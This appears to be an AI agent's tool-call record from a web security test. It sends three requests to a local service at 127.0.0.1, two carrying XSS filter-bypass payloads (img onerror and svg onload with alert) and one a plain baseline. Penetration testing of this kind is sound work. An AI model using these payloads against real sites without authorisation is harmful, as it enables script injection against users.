# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"payload_img_onerror","params":{"identifier":"payload_img_onerror","max-body-size":4096,"query":{"name":"\u003cimg src=x onerror=alert('XSS')\u003e"},"timeout":10,"url":"http://127.0.0.1:33052/page"},"reason":"测试 img/onerror 绕过 script 黑名单","tool_name":"do_http_request"},{"identifier":"payload_svg_onload","params":{"identifier":"payload_svg_onload","max-body-size":4096,"query":{"name":"\u003csvg onload=alert('XSS')\u003e"},"timeout":10,"url":"http://127.0.0.1:33052/page"},"reason":"测试 svg onload 绕过","tool_name":"do_http_request"},{"identifier":"payload_plain_word","params":{"identifier":"payload_plain_word","max-body-size":4096,"query":{"name":"helloXSSworld"},"timeout":10,"url":"http://127.0.0.1:33052/page"},"reason":"基线：确认正常输入是否回显及回显位置","tool_name":"do_http_request"}],"identifier":"probe_xss_filter_bypass"}
```

